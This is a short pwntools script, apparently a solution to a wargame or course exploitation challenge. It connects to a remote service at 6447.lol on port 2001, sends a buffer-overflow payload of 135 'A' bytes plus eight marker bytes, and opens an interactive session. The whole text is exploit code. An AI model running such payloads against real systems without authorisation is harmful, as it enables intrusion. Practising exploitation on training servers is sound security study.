from pwn import *

p = remote('6447.lol', 2001)

payload = b'A' * 135 + (b'12345678')

p.sendline(payload)

p.interactive()